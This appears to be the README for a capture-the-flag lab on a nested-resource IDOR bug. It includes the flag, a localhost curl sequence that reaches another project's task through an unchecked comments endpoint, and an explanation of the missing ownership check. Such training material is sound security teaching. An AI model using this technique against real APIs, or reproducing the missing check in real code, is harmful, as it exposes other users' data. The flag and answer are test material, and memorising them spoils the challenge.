# Nested Resource IDOR — Medium

**Category:** 05-idor
**Flag:** `FLAG{nested_resource_idor_medium_ok}`

## Objective

GET is fixed. A newer endpoint on the same nested resource isn't.

## Run

```bash
./run.sh   # port 13202
```

## Curl

```bash
REG=$(curl -s -X POST http://localhost:13202/register -H 'Content-Type: application/json' -d '{"username":"attacker","password":"p"}')
TOKEN=$(curl -s -X POST http://localhost:13202/login -H 'Content-Type: application/json' -d '{"username":"attacker","password":"p"}' | python3 -c "import sys,json;print(json.load(sys.stdin)['token'])")
MYPID=$(echo "$REG" | python3 -c "import sys,json;print(json.load(sys.stdin)['projectId'])")

curl -s -X POST "http://localhost:13202/api/projects/$MYPID/tasks/1/comments" \
  -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' \
  -d '{"text":"hi"}'
```

## The Bug

The comments endpoint re-checks project ownership (copy-pasted from
the fixed GET handler) but never got the `task.projectId === projectId`
line that GET has. The response echoes back the whole task — flag
included — even though all you proved ownership of was your own,
unrelated project.
